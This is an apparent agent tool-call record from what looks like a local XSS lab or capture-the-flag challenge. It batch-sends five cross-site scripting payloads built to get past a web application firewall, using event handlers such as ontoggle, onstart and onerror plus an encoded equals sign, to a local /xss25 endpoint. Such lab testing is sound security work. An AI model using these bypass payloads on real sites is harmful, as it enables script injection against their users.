# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, test 5 WAF bypass payloads including alternative events and encoding tricks","directly_call_identifier":"xss_waf_bypass_batch_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32785","body":"solution=\u003cdetails open ontoggle=alert('XSS')\u003e\nsolution=\u003cmarquee onstart=alert('XSS')\u003e\nsolution=\u003csvg/onload%3dalert('XSS')\u003e\nsolution=\u003cimg src=x onerror%3dalert('XSS')\u003e\nsolution=\u003cbody onpageshow=alert('XSS')\u003e","concurrent":5,"content-type":"application/x-www-form-urlencoded","keyword":"alert","max-body-size":2048,"method":"POST","paths":"/xss25\n/xss25\n/xss25\n/xss25\n/xss25","redirect-times":0,"timeout":10}}
```

